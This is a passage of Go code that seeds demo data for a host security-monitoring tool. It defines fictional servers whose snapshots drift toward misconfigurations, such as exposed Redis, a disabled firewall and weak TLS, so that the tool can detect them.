		{Protocol: "tcp", BindAddress: "0.0.0.0", Port: 80, PID: 1204, Process: "nginx", User: "www-data", Public: true},
		{Protocol: "tcp", BindAddress: "0.0.0.0", Port: 443, PID: 1205, Process: "nginx", User: "www-data", Public: true},
		{Protocol: "tcp", BindAddress: "0.0.0.0", Port: 8080, PID: 2241, Process: "api-gateway", User: "root", Public: true, ContainerID: gateway.ID, ContainerName: gateway.Name},
	}
	currPorts := append(append([]models.ListeningSocket{}, prevPorts...),
		models.ListeningSocket{Protocol: "tcp", BindAddress: "0.0.0.0", Port: 6379, PID: 3018, Process: "redis-server", User: "redis", Public: true},
		models.ListeningSocket{Protocol: "tcp", BindAddress: "0.0.0.0", Port: 9001, PID: 3387, Process: "portainer-agent", User: "root", Public: true, ContainerID: portainer.ID, ContainerName: portainer.Name},
	)

	prevRules := []models.FirewallRule{ufwRule(22), ufwRule(80), ufwRule(443), ufwRule(8080)}
	currRules := append(append([]models.FirewallRule{}, prevRules...), ufwRule(6379), ufwRule(9001))

	prevProcesses := []models.ProcessInfo{
		{PID: 912, PPID: 1, User: "root", Comm: "sshd", Args: "/usr/sbin/sshd -D"},
		{PID: 1204, PPID: 1, User: "www-data", Comm: "nginx", Args: "nginx: worker process"},
		{PID: 640, PPID: 1, User: "root", Comm: "dockerd", Args: "/usr/bin/dockerd -H fd://"},
		{PID: 2241, PPID: 640, User: "root", Comm: "api-gateway", Args: "/app/api-gateway --listen :8080"},
	}
	currProcesses := append(append([]models.ProcessInfo{}, prevProcesses...),
		models.ProcessInfo{PID: 3018, PPID: 1, User: "redis", Comm: "redis-server", Args: "/usr/bin/redis-server 0.0.0.0:6379"},
		models.ProcessInfo{PID: 3387, PPID: 640, User: "root", Comm: "portainer-agent", Args: "/agent --no-secret"},
	)

	prevServices := []models.ServiceInfo{
		{Unit: "ssh.service", ActiveState: "active", SubState: "running", Description: "OpenBSD Secure Shell server", PID: 912, Process: "sshd", User: "root"},
		{Unit: "nginx.service", ActiveState: "active", SubState: "running", Description: "A high performance web server and a reverse proxy server", PID: 1204, Process: "nginx", User: "www-data"},
		{Unit: "docker.service", ActiveState: "active", SubState: "running", Description: "Docker Application Container Engine", PID: 640, Process: "dockerd", User: "root"},
	}
	currServices := append(append([]models.ServiceInfo{}, prevServices...),
		models.ServiceInfo{Unit: "redis-server.service", ActiveState: "active", SubState: "running", Description: "Advanced key-value store", PID: 3018, Process: "redis-server", User: "redis"},
	)

	prevContainerPackages := []models.ContainerPackageInfo{
		ctrPkg(gateway, "openssl", "3.0.13-0ubuntu3.1", "amd64", "Ubuntu", "dpkg"),
		ctrPkg(gateway, "libssl3", "3.0.13-0ubuntu3.1", "amd64", "Ubuntu", "dpkg"),
		ctrPkg(gateway, "ca-certificates", "20240203", "all", "Ubuntu", "dpkg"),
	}
	currContainerPackages := append(append([]models.ContainerPackageInfo{}, prevContainerPackages...),
		ctrPkg(portainer, "musl", "1.2.4-r2", "x86_64", "Alpine", "apk"),
		ctrPkg(portainer, "libcrypto3", "3.1.4-r5", "x86_64", "Alpine", "apk"),
		ctrPkg(portainer, "curl", "8.5.0-r0", "x86_64", "Alpine", "apk"),
	)

	compliance := &models.CompliancePosture{
		FIPSEnabled:        false,
		CryptoPolicy:       "DEFAULT",
		WeakSSHCrypto:      []string{"cipher:aes128-cbc", "mac:hmac-sha1"},
		SSHKexAlgorithms:   []string{"mlkem768x25519-sha256", "curve25519-sha256"},
		SSHPQCKex:          true,
		AuditdActive:       false,
		AuditRuleCount:     0,
		MACFramework:       "apparmor",
		MACMode:            "enforcing",
		Sysctls:            sysctlHardening(2, 1),
		PassMaxDays:        99999,
		PassMinLen:         8,
		TimeSyncActive:     true,
		TimeSyncService:    "systemd-timesyncd.service",
		AutoUpdatesEnabled: false,
		FapolicydMode:      "absent",
	}

	host := models.Host{
		ID:            "hst_demo_prod_api_1",
		Hostname:      meta.Hostname,
		OS:            meta.OS,
		Distro:        meta.Distro,
		DistroVersion: meta.DistroVersion,
		Kernel:        meta.Kernel,
		Arch:          meta.Arch,
		UptimeSeconds: meta.UptimeSeconds,
		IPs:           meta.IPs,
		AgentVersion:  meta.AgentVersion,
		Tags:          map[string]string{"env": "prod", "role": "api", "region": "eu-central", "owner": "platform-team", "tier": "web", "compliance": "fedramp_moderate"},
		Status:        models.HostStatusOnline,
		CreatedAt:     now.Add(-45 * 24 * time.Hour),
	}

	return hostPlan{
		host: host,
		prev: models.SnapshotFacts{
			Host:              meta,
			Ports:             prevPorts,
			Firewall:          models.FirewallPosture{Backend: "ufw", Active: true, DefaultInbound: "deny", DefaultOutbound: "allow", Rules: prevRules},
			SSH:               ssh,
			Docker:            models.DockerPosture{Available: true, Containers: []models.DockerContainer{gateway}},
			Packages:          packages,
			TLSCerts:          []models.TLSCertInfo{cert},
			Processes:         prevProcesses,
			Services:          prevServices,
			ContainerPackages: prevContainerPackages,
			Compliance:        compliance,
			FIM:               demoFIMEntries(now),
			RuntimeSensor:     demoCoreEBPFSensor(meta.Kernel, 41810, now.Add(-6*time.Hour)),
			SnapshotMode:      models.SnapshotModeFull,
		},
		curr: models.SnapshotFacts{
			Host:              meta,
			Ports:             currPorts,
			Firewall:          models.FirewallPosture{Backend: "ufw", Active: true, DefaultInbound: "deny", DefaultOutbound: "allow", Rules: currRules},
			SSH:               ssh,
			Docker:            models.DockerPosture{Available: true, Containers: []models.DockerContainer{gateway, portainer}},
			Packages:          packages,
			TLSCerts:          []models.TLSCertInfo{cert},
			Processes:         currProcesses,
			Services:          currServices,
			ContainerPackages: currContainerPackages,
			StaleLibraries:    demoStaleLibraries(),
			Compliance:        compliance,
			FIM:               apiDriftedFIM(now),
			RuntimeSensor:     demoCoreEBPFSensor(meta.Kernel, 48210, now.Add(-4*time.Minute)),
			SnapshotMode:      models.SnapshotModeFull,
		},
		prevAt:      now.Add(-6 * time.Hour),
		currAt:      now.Add(-4 * time.Minute),
		firstSeenAt: now.Add(-35 * 24 * time.Hour),
	}
}

func prodDBHost(now time.Time) hostPlan {
	meta := models.HostMetadata{
		Hostname:      "prod-db-edge-2",
		OS:            "linux",
		Distro:        "Ubuntu",
		DistroVersion: "22.04.5 LTS",
		Kernel:        "6.8.0-45-generic",
		Arch:          "amd64",
		UptimeSeconds: 2_419_200,
		IPs:           []string{"198.51.100.22", "10.0.1.24"},
		AgentVersion:  version.Version,
	}
	packages := []models.PackageInfo{
		pkg("postgresql-15", "15.6-0ubuntu0.22.04.1"),
		pkg("postgresql-client-15", "15.6-0ubuntu0.22.04.1"),
		pkg("openssl", "3.0.13-0ubuntu3.1"),
		pkg("curl", "7.81.0-1ubuntu1.20"),
		pkg("systemd", "249.11-0ubuntu3.12"),
		pkg("openssh-server", "1:9.6p1-3ubuntu13.3"),
		pkg("xz-utils", "5.6.0-0ubuntu1"),
		pkg("runc", "1.1.12"),
	}
	ssh := models.SSHConfig{
		Present:                true,
		Port:                   22,
		PermitRootLogin:        "no",
		PasswordAuthentication: "no",
		PubkeyAuthentication:   "yes",
		PermitEmptyPasswords:   "no",
		MaxAuthTries:           3,
		X11Forwarding:          "no",
		AllowUsers:             []string{"dba", "deploy"},
		ConfigFiles:            []string{"/etc/ssh/sshd_config"},
	}
	prevCert := dbCert(now, 12)
	currCert := dbCert(now, 11)
	legacyCert := models.TLSCertInfo{
		Source:         "probe",
		Target:         "prod-db-edge-2:8443",
		Subject:        "CN=prod-db-edge-2",
		Issuer:         "CN=legacy-edge-ca",
		SANs:           []string{"prod-db-edge-2"},
		NotBefore:      now.Add(-800 * 24 * time.Hour),
		NotAfter:       now.Add(200 * 24 * time.Hour),
		DaysRemaining:  200,
		TLSVersion:     "TLS 1.1",
		CipherSuite:    "TLS_RSA_WITH_AES_128_CBC_SHA",
		KeyExchange:    "P-256",
		PQCKeyExchange: false,
		PublicKeyAlgo:  "RSA",
		PublicKeyBits:  1024,
		SignatureAlgo:  "SHA1-RSA",
	}

	exporter := models.DockerContainer{
		ID:            "ctr-pg-exporter",
		Name:          "pg-exporter",
		Image:         "prometheuscommunity/postgres-exporter:v0.15.0",
		State:         "running",
		User:          "root",
		RunningAsRoot: true,
		Privileged:    true,
		HostNetwork:   true,
		Ports: []models.DockerPortBinding{
			{HostIP: "0.0.0.0", HostPort: 9187, ContainerPort: 9187, Protocol: "tcp"},
		},
	}

	socketSSH := models.ListeningSocket{Protocol: "tcp", BindAddress: "0.0.0.0", Port: 22, PID: 733, Process: "sshd", User: "root", Public: true}
	prevPorts := []models.ListeningSocket{
		socketSSH,
		{Protocol: "tcp", BindAddress: "127.0.0.1", Port: 5432, PID: 1811, Process: "postgres", User: "postgres", Public: false},
	}
	currPorts := []models.ListeningSocket{
		socketSSH,
		{Protocol: "tcp", BindAddress: "0.0.0.0", Port: 5432, PID: 1811, Process: "postgres", User: "postgres", Public: true},
		{Protocol: "tcp", BindAddress: "0.0.0.0", Port: 9187, PID: 2740, Process: "pg-exporter", User: "root", Public: true, ContainerID: exporter.ID, ContainerName: exporter.Name},
	}

	prevProcesses := []models.ProcessInfo{
		{PID: 733, PPID: 1, User: "root", Comm: "sshd", Args: "/usr/sbin/sshd -D"},
		{PID: 1811, PPID: 1, User: "postgres", Comm: "postgres", Args: "/usr/lib/postgresql/15/bin/postgres"},
		{PID: 520, PPID: 1, User: "root", Comm: "dockerd", Args: "/usr/bin/dockerd -H fd://"},
	}
	currProcesses := append(append([]models.ProcessInfo{}, prevProcesses...),
		models.ProcessInfo{PID: 2740, PPID: 520, User: "root", Comm: "pg-exporter", Args: "/bin/pg_exporter --web.listen-address=:9187"},
	)

	prevServices := []models.ServiceInfo{
		{Unit: "ssh.service", ActiveState: "active", SubState: "running", Description: "OpenBSD Secure Shell server", PID: 733, Process: "sshd", User: "root"},
		{Unit: "postgresql.service", ActiveState: "active", SubState: "running", Description: "PostgreSQL RDBMS", PID: 1811, Process: "postgres", User: "postgres"},
		{Unit: "docker.service", ActiveState: "active", SubState: "running", Description: "Docker Application Container Engine", PID: 520, Process: "dockerd", User: "root"},
	}
	currServices := append([]models.ServiceInfo{}, prevServices...)

	currContainerPackages := []models.ContainerPackageInfo{
		ctrPkg(exporter, "musl", "1.2.4-r2", "x86_64", "Alpine", "apk"),
		ctrPkg(exporter, "libssl3", "3.1.6-r0", "x86_64", "Alpine", "apk"),
		ctrPkg(exporter, "busybox", "1.36.1-r19", "x86_64", "Alpine", "apk"),
	}

	compliance := &models.CompliancePosture{
		FIPSEnabled:          false,
		CryptoPolicy:         "DEFAULT",
		SSHKexAlgorithms:     []string{"curve25519-sha256", "diffie-hellman-group14-sha256"},
		SSHPQCKex:            false,
		AuditdActive:         true,
		AuditRuleCount:       18,
		AuditMaxLogAction:    "rotate",
		AuditSpaceLeftAction: "syslog",
		MACFramework:         "apparmor",
		MACMode:              "permissive",
		Sysctls:              sysctlHardening(1, 0),
		PassMaxDays:          90,
		PassMinLen:           14,
		TimeSyncActive:       false,
		AutoUpdatesEnabled:   true,
		AutoUpdatesService:   "unattended-upgrades",
		FapolicydMode:        "absent",
	}

	host := models.Host{
		ID:            "hst_demo_prod_db_edge_2",
		Hostname:      meta.Hostname,
		OS:            meta.OS,
		Distro:        meta.Distro,
		DistroVersion: meta.DistroVersion,
		Kernel:        meta.Kernel,
		Arch:          meta.Arch,
		UptimeSeconds: meta.UptimeSeconds,
		IPs:           meta.IPs,
		AgentVersion:  meta.AgentVersion,
		Tags:          map[string]string{"env": "prod", "role": "database", "region": "us-east", "owner": "data-platform", "tier": "critical", "compliance": "pci_dss"},
		Status:        models.HostStatusOnline,
		CreatedAt:     now.Add(-63 * 24 * time.Hour),
	}

	return hostPlan{
		host: host,
		prev: models.SnapshotFacts{
			Host:          meta,
			Ports:         prevPorts,
			Firewall:      models.FirewallPosture{Backend: "ufw", Active: true, DefaultInbound: "deny", DefaultOutbound: "allow", Rules: []models.FirewallRule{ufwRuleFrom(22, "10.0.0.0/8")}},
			SSH:           ssh,
			Docker:        models.DockerPosture{Available: true, Containers: []models.DockerContainer{}},
			Packages:      packages,
			TLSCerts:      []models.TLSCertInfo{prevCert, legacyCert},
			Processes:     prevProcesses,
			Services:      prevServices,
			Compliance:    compliance,
			FIM:           demoFIMEntries(now),
			RuntimeSensor: demoCoreEBPFSensor(meta.Kernel, 25050, now.Add(-8*time.Hour)),
			SnapshotMode:  models.SnapshotModeFull,
		},
		curr: models.SnapshotFacts{
			Host:              meta,
			Ports:             currPorts,
			Firewall:          models.FirewallPosture{Backend: "ufw", Active: false, DefaultInbound: "allow", DefaultOutbound: "allow", Rules: []models.FirewallRule{}},
			SSH:               ssh,
			Docker:            models.DockerPosture{Available: true, Containers: []models.DockerContainer{exporter}},
			Packages:          packages,
			TLSCerts:          []models.TLSCertInfo{currCert, legacyCert},
			Processes:         currProcesses,
			Services:          currServices,
			ContainerPackages: currContainerPackages,
			Compliance:        compliance,
			FIM:               demoFIMEntries(now),
			RuntimeSensor:     demoCoreEBPFSensor(meta.Kernel, 31450, now.Add(-3*time.Minute)),
			SnapshotMode:      models.SnapshotModeFull,
		},
		prevAt:      now.Add(-8 * time.Hour),
		currAt:      now.Add(-3 * time.Minute),
		firstSeenAt: now.Add(-25 * 24 * time.Hour),
	}
}

func db01Host(now time.Time) hostPlan {
	meta := models.HostMetadata{
		Hostname:      "db-01",
		OS:            "linux",
		Distro:        "Red Hat Enterprise Linux",
		DistroVersion: "9.4",
		Kernel:        "5.14.0-427.13.1.el9_4.x86_64",
		Arch:          "x86_64",
		UptimeSeconds: 1_762_800,
		IPs:           []string{"10.20.4.11"},
		AgentVersion:  version.Version,
	}
	packages := []models.PackageInfo{
		rpmPkg("openssh-server", "9.6p1-1.el9"),
		rpmPkg("postgresql-15", "15.8-1.el9"),
		rpmPkg("openssl", "3.0.13-1.el9"),
	}
	ssh := models.SSHConfig{
		Present:                true,
		Port:                   22,
		PermitRootLogin:        "no",
		PasswordAuthentication: "no",
		PubkeyAuthentication:   "yes",
		PermitEmptyPasswords:   "no",
		MaxAuthTries:           3,
		X11Forwarding:          "no",
		AllowUsers:             []string{"dba", "deploy"},
		ConfigFiles:            []string{"/etc/ssh/sshd_config"},
	}
	sshSocket := models.ListeningSocket{Protocol: "tcp", BindAddress: "0.0.0.0", Port: 22, PID: 811, Process: "sshd", User: "root", Public: true}
	pgSocket := models.ListeningSocket{Protocol: "tcp", BindAddress: "127.0.0.1", Port: 5432, PID: 1604, Process: "postgres", User: "postgres", Public: false}
	cert := models.TLSCertInfo{
		Source:         "file",
		Target:         "db-01:5432",
		Subject:        "CN=db-01",
		Issuer:         "CN=Vulnfrog Internal CA",
		SANs:           []string{"db-01", "10.20.4.11"},
		NotBefore:      now.Add(-275 * 24 * time.Hour),
		NotAfter:       now.Add(90 * 24 * time.Hour),
		DaysRemaining:  90,
		TLSVersion:     "TLS 1.3",
		CipherSuite:    "TLS_AES_256_GCM_SHA384",
		KeyExchange:    "SecP256r1MLKEM768",
		PQCKeyExchange: true,
		PublicKeyAlgo:  "ECDSA",
		PublicKeyBits:  256,
		SignatureAlgo:  "ECDSA-SHA256",
	}
	compliance := &models.CompliancePosture{
		FIPSEnabled:          true,
		CryptoPolicy:         "FIPS",
		SSHKexAlgorithms:     []string{"mlkem768x25519-sha256", "sntrup761x25519-sha512"},
		SSHPQCKex:            true,
		AuditdActive:         true,
		AuditRuleCount:       42,
		AuditMaxLogAction:    "syslog",
		AuditSpaceLeftAction: "email",
		MACFramework:         "selinux",
		MACMode:              "enforcing",
		Sysctls:              sysctlHardening(2, 0),
		PassMaxDays:          60,
		PassMinLen:           15,
		TimeSyncActive:       true,
		TimeSyncService:      "chronyd.service",
		AutoUpdatesEnabled:   true,
		AutoUpdatesService:   "dnf-automatic",
		FapolicydMode:        "enforcing",
		FapolicydIntegrity:   "sha256",
	}
	processes := []models.ProcessInfo{
		{PID: 811, PPID: 1, User: "root", Comm: "sshd", Args: "/usr/sbin/sshd -D"},
		{PID: 1604, PPID: 1, User: "postgres", Comm: "postgres", Args: "/usr/pgsql-15/bin/postgres -D /var/lib/pgsql/15/data"},
	}
	services := []models.ServiceInfo{
		{Unit: "sshd.service", ActiveState: "active", SubState: "running", Description: "OpenSSH server daemon", PID: 811, Process: "sshd", User: "root"},
		{Unit: "postgresql-15.service", ActiveState: "active", SubState: "running", Description: "PostgreSQL 15 database server", PID: 1604, Process: "postgres", User: "postgres"},
		{Unit: "auditd.service", ActiveState: "active", SubState: "running", Description: "Security Auditing Service", PID: 704, Process: "auditd", User: "root"},
		{Unit: "fapolicyd.service", ActiveState: "active", SubState: "running", Description: "File Access Policy Daemon", PID: 918, Process: "fapolicyd", User: "root"},
	}
	facts := models.SnapshotFacts{
		Host:       meta,
		Ports:      []models.ListeningSocket{sshSocket, pgSocket},
		Firewall:   models.FirewallPosture{Backend: "firewalld", Active: true, DefaultInbound: "deny", DefaultOutbound: "allow", Rules: []models.FirewallRule{ufwRuleFrom(22, "10.0.0.0/8")}},
		SSH:        ssh,
		Docker:     models.DockerPosture{Available: false, Containers: []models.DockerContainer{}},
		Packages:   packages,
		TLSCerts:   []models.TLSCertInfo{cert},
		Processes:  processes,
		Services:   services,
		Compliance: compliance,
		FIM:        demoFIMEntries(now),
		RuntimeSensor: &models.RuntimeSensorStatus{
			Enabled:        false,
			Active:         false,
			Mode:           models.RuntimeModeDisabled,
			KernelVersion:  meta.Kernel,
			BTFAvailable:   true,
			ProbesAttached: []string{},
			Reason:         "eBPF runtime sensor disabled by configuration",
			UpdatedAt:      now.Add(-2 * time.Minute),
		},
		SnapshotMode: models.SnapshotModeFull,
	}
	prevFacts := facts
	prevSensor := *facts.RuntimeSensor
	prevSensor.UpdatedAt = now.Add(-9 * time.Hour)
	prevFacts.RuntimeSensor = &prevSensor
	host := models.Host{
		ID:            "hst_demo_db_01",
		Hostname:      meta.Hostname,
		OS:            meta.OS,
		Distro:        meta.Distro,
		DistroVersion: meta.DistroVersion,
		Kernel:        meta.Kernel,
		Arch:          meta.Arch,
		UptimeSeconds: meta.UptimeSeconds,
		IPs:           meta.IPs,
		AgentVersion:  meta.AgentVersion,
		Tags:          map[string]string{"env": "prod", "role": "database", "region": "us-gov-east", "tier": "fedramp", "owner": "data-platform", "compliance": "fedramp_high"},
		Status:        models.HostStatusOnline,
		CreatedAt:     now.Add(-120 * 24 * time.Hour),
	}
	return hostPlan{
		host:        host,
		prev:        prevFacts,
		curr:        facts,
		prevAt:      now.Add(-9 * time.Hour),
		currAt:      now.Add(-2 * time.Minute),
		firstSeenAt: now.Add(-20 * 24 * time.Hour),
	}
}

func demoStaleLibraries() []models.StaleLibraryProcess {
	libs := []string{
		"/usr/lib/x86_64-linux-gnu/libssl.so.3",
		"/usr/lib/x86_64-linux-gnu/libcrypto.so.3",
	}
	return []models.StaleLibraryProcess{
		{PID: 1200, Comm: "nginx", User: "www-data", Service: "nginx.service", ListeningPorts: []int{80, 443}, DeletedLibs: append([]string(nil), libs...)},
		{PID: 1205, Comm: "nginx", User: "www-data", Service: "nginx.service", ListeningPorts: []int{80, 443}, DeletedLibs: append([]string(nil), libs...)},
	}
}

func demoDriftedAgentVersion() string {
	switch version.Version {
	case "0.13.0":
		return "0.12.1"
	case "0.12.1":
		return "0.12.0"
	case "0.12.0":
		return "0.11.3"
	case "0.11.3":
		return "0.11.2"
	case "0.11.2":
		return "0.11.1"
	case "0.11.1":
		return "0.11.0"
	case "0.11.0":
		return "0.10.3"
	case "0.10.3":
		return "0.10.2"
	case "0.10.2":
		return "0.10.1"
	case "0.10.1":
		return "0.10.0"
	case "0.10.0":
		return "0.9.0"
	default:
		return "0.12.1"
	}
}

func workerEdgeHost(now time.Time) hostPlan {
	meta := models.HostMetadata{
		Hostname:      "worker-edge-3",
		OS:            "linux",
		Distro:        "Debian",
		DistroVersion: "12.5",
		Kernel:        "6.8.12-amd64",
		Arch:          "amd64",
		UptimeSeconds: 907_200,
		IPs:           []string{"203.0.113.77", "10.0.3.30"},
		AgentVersion:  demoDriftedAgentVersion(),
	}
	packages := []models.PackageInfo{
		debPkg("runc", "1.1.11"),
		debPkg("openssl", "3.0.13-0ubuntu3.2"),
		debPkg("curl", "8.5.0"),
	}
	ssh := models.SSHConfig{
		Present:                true,
		Port:                   22,
		PermitRootLogin:        "no",
		PasswordAuthentication: "no",
		PubkeyAuthentication:   "yes",
		PermitEmptyPasswords:   "no",
		MaxAuthTries:           4,
		X11Forwarding:          "no",
		ConfigFiles:            []string{"/etc/ssh/sshd_config"},
	}
	sshSocket := models.ListeningSocket{Protocol: "tcp", BindAddress: "0.0.0.0", Port: 22, PID: 688, Process: "sshd", User: "root", Public: true}
	cert := models.TLSCertInfo{
		Source:         "probe",
		Target:         "worker-edge-3:443",
		Subject:        "CN=worker-edge-3",
		Issuer:         "CN=Acme Edge CA",
		SANs:           []string{"worker-edge-3"},
		NotBefore:      now.Add(-120 * 24 * time.Hour),
		NotAfter:       now.Add(60 * 24 * time.Hour),
		DaysRemaining:  60,
		TLSVersion:     "TLS 1.3",
		CipherSuite:    "TLS_AES_256_GCM_SHA384",
		KeyExchange:    "X25519",
		PQCKeyExchange: false,
		PublicKeyAlgo:  "RSA",
		PublicKeyBits:  2048,
		SignatureAlgo:  "SHA256-RSA",
	}
	compliance := &models.CompliancePosture{
		FIPSEnabled:          false,
		CryptoPolicy:         "DEFAULT",
		SSHKexAlgorithms:     []string{"curve25519-sha256"},
		SSHPQCKex:            false,
		AuditdActive:         true,
		AuditRuleCount:       12,
		AuditMaxLogAction:    "rotate",
		AuditSpaceLeftAction: "syslog",
		MACFramework:         "apparmor",
		MACMode:              "enforcing",
		Sysctls:              sysctlHardening(2, 0),
		PassMaxDays:          90,
		PassMinLen:           12,
		TimeSyncActive:       true,
		TimeSyncService:      "chronyd.service",
		AutoUpdatesEnabled:   false,
		FapolicydMode:        "absent",
	}
	processes := []models.ProcessInfo{
		{PID: 688, PPID: 1, User: "root", Comm: "sshd", Args: "/usr/sbin/sshd -D"},
		{PID: 1422, PPID: 1, User: "worker", Comm: "worker", Args: "/usr/local/bin/worker --queue=edge"},
	}
	services := []models.ServiceInfo{
		{Unit: "ssh.service", ActiveState: "active", SubState: "running", Description: "OpenBSD Secure Shell server", PID: 688, Process: "sshd", User: "root"},
		{Unit: "auditd.service", ActiveState: "active", SubState: "running", Description: "Linux Audit daemon", PID: 611, Process: "auditd", User: "root"},
	}
	facts := models.SnapshotFacts{
		Host:          meta,
		Ports:         []models.ListeningSocket{sshSocket},
		Firewall:      models.FirewallPosture{Backend: "nftables", Active: true, DefaultInbound: "deny", DefaultOutbound: "allow", Rules: []models.FirewallRule{ufwRuleFrom(22, "10.0.0.0/8")}},
		SSH:           ssh,
		Docker:        models.DockerPosture{Available: false, Containers: []models.DockerContainer{}},
		Packages:      packages,
		TLSCerts:      []models.TLSCertInfo{cert},
		Processes:     processes,
		Services:      services,
		Compliance:    compliance,
		FIM:           demoFIMEntries(now),
		RuntimeSensor: demoCoreEBPFSensor(meta.Kernel, 19840, now.Add(-90*time.Second)),
		SnapshotMode:  models.SnapshotModeFull,
	}
	prevFacts := facts
	prevFacts.RuntimeSensor = demoCoreEBPFSensor(meta.Kernel, 13440, now.Add(-7*time.Hour))
	host := models.Host{
		ID:            "hst_demo_worker_edge_3",
		Hostname:      meta.Hostname,
		OS:            meta.OS,
		Distro:        meta.Distro,
		DistroVersion: meta.DistroVersion,
		Kernel:        meta.Kernel,
		Arch:          meta.Arch,
		UptimeSeconds: meta.UptimeSeconds,
		IPs:           meta.IPs,
		AgentVersion:  meta.AgentVersion,
		Tags:          map[string]string{"env": "prod", "role": "worker", "region": "us-west", "owner": "edge-team", "tier": "batch", "compliance": "soc2"},
		Status:        models.HostStatusOnline,
		CreatedAt:     now.Add(-45 * 24 * time.Hour),
	}
	return hostPlan{
		host:        host,
		prev:        prevFacts,
		curr:        facts,
		prevAt:      now.Add(-7 * time.Hour),
		currAt:      now.Add(-90 * time.Second),
		firstSeenAt: now.Add(-8 * 24 * time.Hour),
	}
}

func dbCert(now time.Time, days int) models.TLSCertInfo {
	return models.TLSCertInfo{
		Source:        "file",
		Target:        "prod-db-edge-2:5432",
		Subject:       "CN=prod-db-edge-2",
		Issuer:        "CN=prod-db-edge-2",
		SANs:          []string{"prod-db-edge-2", "10.0.1.24"},
		NotBefore:     now.Add(-360 * 24 * time.Hour),
		NotAfter:      now.Add(time.Duration(days) * 24 * time.Hour),
		DaysRemaining: days,
		SelfSigned:    true,
	}
}

func pkg(name, version string) models.PackageInfo {
	return models.PackageInfo{Name: name, Version: version, Arch: "amd64", Ecosystem: "ubuntu", Manager: "apt"}
}

func debPkg(name, version string) models.PackageInfo {
	return models.PackageInfo{Name: name, Version: version, Arch: "amd64", Ecosystem: "debian", Manager: "apt"}
}

func rpmPkg(name, version string) models.PackageInfo {
	return models.PackageInfo{Name: name, Version: version, Arch: "x86_64", Ecosystem: "rhel", Manager: "dnf"}
}

func intPtr(v int) *int { return &v }

func sysctlHardening(aslr, ipForward int) models.SysctlHardening {
	return models.SysctlHardening{
		ASLR:            intPtr(aslr),
		IPForward:       intPtr(ipForward),
		RPFilter:        intPtr(1),
		AcceptRedirects: intPtr(0),
		TCPSyncookies:   intPtr(1),
		SUIDDumpable:    intPtr(0),
		DmesgRestrict:   intPtr(1),
	}
}

func ctrPkg(container models.DockerContainer, name, version, arch, ecosystem, manager string) models.ContainerPackageInfo {
	return models.ContainerPackageInfo{
		ContainerID:   container.ID,
		ContainerName: container.Name,
		Image:         container.Image,
		Name:          name,
		Version:       version,
		Arch:          arch,
		Ecosystem:     ecosystem,
		Manager:       manager,
	}
}

func ufwRule(port int) models.FirewallRule {
	return ufwRuleFrom(port, "Anywhere")
}

func ufwRuleFrom(port int, from string) models.FirewallRule {
	return models.FirewallRule{Action: "allow", Direction: "in", Protocol: "tcp", Port: fmt.Sprintf("%d", port), From: from}
}
